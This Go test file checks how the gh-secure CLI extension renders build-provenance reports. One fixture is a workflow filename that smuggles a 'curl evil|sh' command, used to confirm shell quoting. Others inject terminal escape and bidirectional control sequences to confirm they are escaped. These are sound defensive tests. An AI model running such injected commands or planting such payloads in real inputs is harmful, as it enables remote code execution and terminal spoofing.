package ui

import (
	"bytes"
	"strings"
	"testing"

	"github.com/GitHubSecurityLab/gh-secure/internal/provenance"
	"github.com/GitHubSecurityLab/gh-secure/internal/repository"
)

var provenanceTarget = repository.Target{Host: "github.com", Owner: "o", Name: "r"}

func renderProvenance(t *testing.T, streams Streams, report ProvenanceReport) string {
	t.Helper()
	var out bytes.Buffer
	streams.Out = &out
	if report.Target == (repository.Target{}) {
		report.Target = provenanceTarget
	}
	if err := streams.RenderProvenance(report); err != nil {
		t.Fatal(err)
	}
	return out.String()
}

const notSetUp = "Result: Build provenance isn't set up"

func TestProvenanceReportLeadsWithVerdict(t *testing.T) {
	sha := strings.Repeat("a", 40)
	twoWorkflows := map[string][]byte{"a.yml": nil, "b.yml": nil}
	tests := []struct {
		name     string
		scan     provenance.WorkflowScan
		findings []provenance.ConfigurationFinding
		verdict  string
		guidance string
	}{
		{
			name:     "missing",
			scan:     provenance.WorkflowScan{SHA: sha},
			findings: []provenance.ConfigurationFinding{{State: provenance.StateMissing}, {State: provenance.StateMissing}},
			verdict:  notSetUp,
			guidance: "Where to add it",
		},
		{
			name:     "configured wins",
			scan:     provenance.WorkflowScan{SHA: sha},
			findings: []provenance.ConfigurationFinding{{State: provenance.StateMissing}, {State: provenance.StateConfigured}},
			verdict:  "Result: Build provenance is set up",
			guidance: "gh attestation verify",
		},
		{
			name:     "review only",
			scan:     provenance.WorkflowScan{SHA: sha},
			findings: []provenance.ConfigurationFinding{{State: provenance.StateReview}},
			verdict:  notSetUp,
			guidance: "These steps might publish; attest anything they release",
		},
		{
			name:     "unrecognized run steps are not publishers",
			scan:     provenance.WorkflowScan{SHA: sha, Sources: twoWorkflows},
			findings: []provenance.ConfigurationFinding{{State: provenance.StateReview, Unrecognized: true}},
			verdict:  notSetUp,
			guidance: "subject-path: <path or glob of the files you publish>",
		},
		{
			name:     "no workflows",
			scan:     provenance.WorkflowScan{SHA: sha, Absent: true},
			verdict:  notSetUp,
			guidance: "The default branch has no .github/workflows directory",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			text := renderProvenance(t, Streams{}, ProvenanceReport{Scan: tt.scan, Findings: tt.findings})
			lines := strings.Split(strings.TrimSpace(text), "\n")
			if len(lines) < 3 || lines[2] != tt.verdict {
				t.Fatalf("verdict should follow the header, want %q:\n%s", tt.verdict, text)
			}
			if !strings.Contains(text, tt.guidance) {
				t.Fatalf("missing %q:\n%s", tt.guidance, text)
			}
		})
	}
}

func TestMissingFindingShowsLocationAndFix(t *testing.T) {
	sha := strings.Repeat("b", 40)
	text := renderProvenance(t, Streams{}, ProvenanceReport{
		Scan: provenance.WorkflowScan{SHA: sha},
		Findings: []provenance.ConfigurationFinding{{
			Workflow: ".github/workflows/release.yml", Job: "release", State: provenance.StateMissing,
			Kind: provenance.KindRelease, Step: "Create GitHub release", Line: 49,
			Command: "gh release create v1 dist/*", Subjects: []string{"dist/*"},
		}},
	})
	for _, want := range []string{
		`.github/workflows/release.yml:49  job release, step "Create GitHub release"`,
		"Publishes: GitHub release files",
		"Runs:      gh release create v1 dist/*",
		"View:      https://github.com/o/r/blob/" + sha + "/.github/workflows/release.yml#L49",
		"Add to job release:",
		`subject-path: "dist/*"`,
		"gh attestation verify <downloaded release file> --repo o/r",
	} {
		if !strings.Contains(text, want) {
			t.Fatalf("missing %q:\n%s", want, text)
		}
	}
}

func TestUnrecognizedRunStepsAreListedOnlyInDetail(t *testing.T) {
	findings := []provenance.ConfigurationFinding{
		{Workflow: ".github/workflows/ci.yml", Job: "test", State: provenance.StateMissing, Kind: provenance.KindNPM},
		{Workflow: ".github/workflows/ci.yml", Job: "test", Step: "Test", Line: 21, Command: "pytest", State: provenance.StateReview, Unrecognized: true},
		{Workflow: ".github/workflows/ci.yml", Job: "test", Step: "Lint", Line: 9, Command: "ruff check", State: provenance.StateReview, Unrecognized: true},
	}
	report := ProvenanceReport{Scan: provenance.WorkflowScan{SHA: "c"}, Findings: findings}
	collapsed := renderProvenance(t, Streams{}, report)
	if strings.Contains(collapsed, "not recognized") || strings.Contains(collapsed, "pytest") {
		t.Fatalf("collapsed:\n%s", collapsed)
	}
	report.Details = true
	detailed := renderProvenance(t, Streams{}, report)
	lint, test := strings.Index(detailed, "ci.yml:9"), strings.Index(detailed, "ci.yml:21")
	if lint < 0 || test < lint || !strings.Contains(detailed, "Run steps not recognized as publishing") {
		t.Fatalf("details should list steps in file order:\n%s", detailed)
	}
}

func TestProvenanceLayoutsFollowOutputMode(t *testing.T) {
	report := ProvenanceReport{
		Scan:     provenance.WorkflowScan{SHA: strings.Repeat("d", 40), Skipped: []provenance.SkippedWorkflow{{Entry: "linked.yml", Reason: "symlink"}}},
		Findings: []provenance.ConfigurationFinding{{State: provenance.StateMissing}},
	}
	plain := renderProvenance(t, Streams{}, report)
	if strings.ContainsAny(plain, "✗⚠ℹ═") || !strings.Contains(plain, "Build provenance for o/r (default branch at ddddddd)") ||
		!strings.Contains(plain, "linked.yml: symlink") {
		t.Fatalf("plain:\n%s", plain)
	}
	terminal := renderProvenance(t, Streams{TerminalOutput: true}, report)
	for _, want := range []string{"Build Provenance", "ℹ Repository: o/r", "✗ Build provenance isn't set up", "⚠ 1 workflow entry wasn't inspected"} {
		if !strings.Contains(terminal, want) {
			t.Fatalf("terminal lacks %q:\n%s", want, terminal)
		}
	}
}

func TestProvenanceReportEscapesRepositoryControlledText(t *testing.T) {
	text := renderProvenance(t, Streams{TerminalOutput: true}, ProvenanceReport{
		Scan: provenance.WorkflowScan{
			SHA:     strings.Repeat("a", 40),
			Skipped: []provenance.SkippedWorkflow{{Entry: "x\x1b[2J.yml", Reason: "odd\x07"}},
		},
		Findings: []provenance.ConfigurationFinding{
			{
				Workflow: ".github/workflows/\x1b]8;;https://example.invalid\x07x.yml", Job: "ship\x1b[2J",
				Publisher: "vendor/\x9b31mpublish\u202e@v1", State: provenance.StateMissing, Line: 3,
				Step: "line\nbreak", Command: "npm publish \x1b[31m",
			},
			{Workflow: "w.yml", Job: "j", State: provenance.StateReview, Detail: "detail\x1b[0m"},
			{Workflow: "w.yml", Job: "j", State: provenance.StateReview, Publisher: "vendor/\x9b31mpublish\u202e@v1"},
		},
	})
	for _, raw := range []string{"\x1b", "\x07", "\x9b", "\u202e", "line\nbreak"} {
		if strings.Contains(text, raw) {
			t.Fatalf("raw control %q reached the terminal: %q", raw, text)
		}
	}
	for _, visible := range []string{`\x1b]8;;https://example.invalid\x07`, `ship\x1b[2J`, `line\x0abreak`, `detail\x1b[0m`, `x\x1b[2J.yml`, `vendor/\x9b31mpublish\u202e@v1`} {
		if !strings.Contains(text, visible) {
			t.Fatalf("missing visible escape %q: %s", visible, text)
		}
	}
	if !strings.Contains(text, "/blob/"+strings.Repeat("a", 40)+"/.github/workflows/%1B%5D8%3B%3Bhttps://example.invalid%07x.yml#L3") {
		t.Fatalf("link path should be percent-encoded:\n%s", text)
	}
}

func TestAssistCommandIsOfferedOnlyWhereAssistAcceptsTheJob(t *testing.T) {
	const file = ".github/workflows/x;curl evil|sh;'.yml"
	accepted := []byte(`permissions:
  contents: read
jobs:
  push:
    steps:
      - id: build
        uses: docker/build-push-action@v6
        with:
          push: true
          tags: ghcr.io/o/r:latest
`)
	const quoted = `provenance assist --repo o/r --workflow '.github/workflows/x;curl evil|sh;'\''.yml' --job push --consent`
	const buildPush = "docker/build-push-action@v6"
	release := []byte(`permissions:
  contents: write
jobs:
  push:
    steps:
      - run: gh release create v1 dist/*
`)
	tests := []struct {
		name, host, want string
		source           []byte
		kind, publisher  string
		subjects         []string
	}{
		{"gh release with literal files", "github.com", "\n      gh secure " + quoted + "\n", release, provenance.KindRelease, "", []string{"dist/*"}},
		{"gh release without files", "github.com", "", release, provenance.KindRelease, "", nil},
		{"github.com", "github.com", "\n      gh secure " + quoted + "\n", accepted, provenance.KindOCI, buildPush, nil},
		{"assist needs a github.com remote", "ghe.example.com", "", accepted, provenance.KindOCI, buildPush, nil},
		{"no explicit permissions", "github.com", "", accepted[len("permissions:\n  contents: read\n"):], provenance.KindOCI, buildPush, nil},
		{"source unavailable", "github.com", "", nil, provenance.KindOCI, buildPush, nil},
		{"second YAML document", "github.com", "", append(append([]byte{}, accepted...), "---\nname: other\n"...), provenance.KindOCI, buildPush, nil},
		{"job permissions not a map", "github.com", "", []byte(strings.Replace(string(accepted), "  push:\n", "  push:\n    permissions: read-all\n", 1)), provenance.KindOCI, buildPush, nil},
		{"other publisher in an assistable job", "github.com", "", accepted, provenance.KindNPM, "", nil},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			sources := map[string][]byte{}
			if tt.source != nil {
				sources[file] = tt.source
			}
			text := renderProvenance(t, Streams{}, ProvenanceReport{
				Target: repository.Target{Host: tt.host, Owner: "o", Name: "r"},
				Scan:   provenance.WorkflowScan{SHA: strings.Repeat("e", 40), Sources: sources},
				Findings: []provenance.ConfigurationFinding{{
					Workflow: file, Job: "push", State: provenance.StateMissing,
					Kind: tt.kind, Publisher: tt.publisher, StepID: "build", Subjects: tt.subjects,
				}},
			})
			if tt.want == "" && strings.Contains(text, "provenance assist") || !strings.Contains(text, tt.want) {
				t.Fatalf("assist offer, want %q:\n%s", tt.want, text)
			}
		})
	}
}

func TestProvenanceCommandsNameEnterpriseHosts(t *testing.T) {
	findings := []provenance.ConfigurationFinding{
		{Workflow: ".github/workflows/release.yml", Job: "release", State: provenance.StateMissing, Kind: provenance.KindRelease},
	}
	scan := provenance.WorkflowScan{SHA: strings.Repeat("a", 40)}
	enterprise := renderProvenance(t, Streams{}, ProvenanceReport{
		Target: repository.Target{Host: "ghe.example.com", Owner: "o", Name: "r"}, Scan: scan, Findings: findings,
	})
	for _, want := range []string{
		"Build provenance for ghe.example.com/o/r",
		"--repo o/r --hostname ghe.example.com",
	} {
		if !strings.Contains(enterprise, want) {
			t.Fatalf("missing %q:\n%s", want, enterprise)
		}
	}
	dotcom := renderProvenance(t, Streams{}, ProvenanceReport{Scan: scan, Findings: findings})
	if strings.Contains(dotcom, "--hostname") || strings.Contains(dotcom, "github.com/o/r (") {
		t.Fatalf("github.com output should not name the host:\n%s", dotcom)
	}
}
